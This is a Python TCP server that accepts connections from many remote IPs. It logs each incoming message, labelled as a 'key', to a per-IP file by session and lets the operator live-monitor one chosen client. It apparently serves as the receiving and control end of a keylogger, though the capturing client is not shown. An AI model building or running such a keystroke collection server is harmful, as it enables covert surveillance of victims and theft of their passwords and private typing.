import socket
import threading
import os
import time

HOST = "0.0.0.0"
PORT = 5000

client_connections = {}
monitor_ip = None
lock = threading.Lock()

def handle_client(conn, addr, base_path):
    ip = addr[0]
    file_path = os.path.join(base_path, f"{ip}.txt")

    with open(file_path, "a") as f:
        
        f.write(f"\n---------- Session started at : {time.strftime('%Y-%m-%d %H:%M:%S')} ----------\n")

        while True:
            try:
                data = conn.recv(1024)
                if not data:
                    break
                key = data.decode()


                f.write(f"{key}\n")
                f.flush()

                with lock:
                    if monitor_ip == ip:
                        print(f"[SERVER] [CLIENT IP:{ip}] {key}")

            except Exception as e:
                print(f"[SERVER] Error with {ip}: {e}")
                break

    conn.close()
    print(f"[SERVER] Client with ip:{ip} disconnected")
    with lock:
        if ip in client_connections:
            del client_connections[ip]


def monitor_clients(interval):
    global monitor_ip
    while True:
        time.sleep(interval)
        with lock:
            if client_connections:
                print("\n----------Available clients----------")
                for ip in client_connections.keys():
                    print(ip)
                chosen = input("Choose an IP to monitor, enter exit to shutdown: ").strip()
                if chosen in client_connections:
                    monitor_ip = chosen
                    print(f"---------- Monitoring {chosen} ----------")
                elif chosen.lower()=="exit":
                    print("[SERVER] Server shutting down")
                    os._exit(1)
                else:
                    print("Invalid IP chosen.")


def run_server(base_path):
    interval = int(input("Enter monitoring interval (seconds): "))
    threading.Thread(target=monitor_clients, args=(interval,), daemon=True).start()

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind((HOST, PORT))
        s.listen()
        print(f"[SERVER] Server listening on {HOST}:{PORT}...")

        try:
            while True:
                conn, addr = s.accept()
                print(f"[SERVER] Server connected with ip:{addr}")
                ip = addr[0]
                with lock:
                    client_connections[ip] = conn
                thread = threading.Thread(target=handle_client, args=(conn, addr, base_path))
                thread.daemon = True
                thread.start()
        except Exception as e:
            print("\n[SERVER] Shutting down server due to error")
        finally:
            with lock:
                for ip, conn in client_connections.items():
                    try:
                        conn.close()
                    except:
                        pass
                client_connections.clear()
            print("[SERVER] All connections closed")

if __name__ == "__main__":
    base_path = input("Enter directory path to store client logs: ").strip()
    if not os.path.exists(base_path):
        os.makedirs(base_path)
    run_server(base_path)
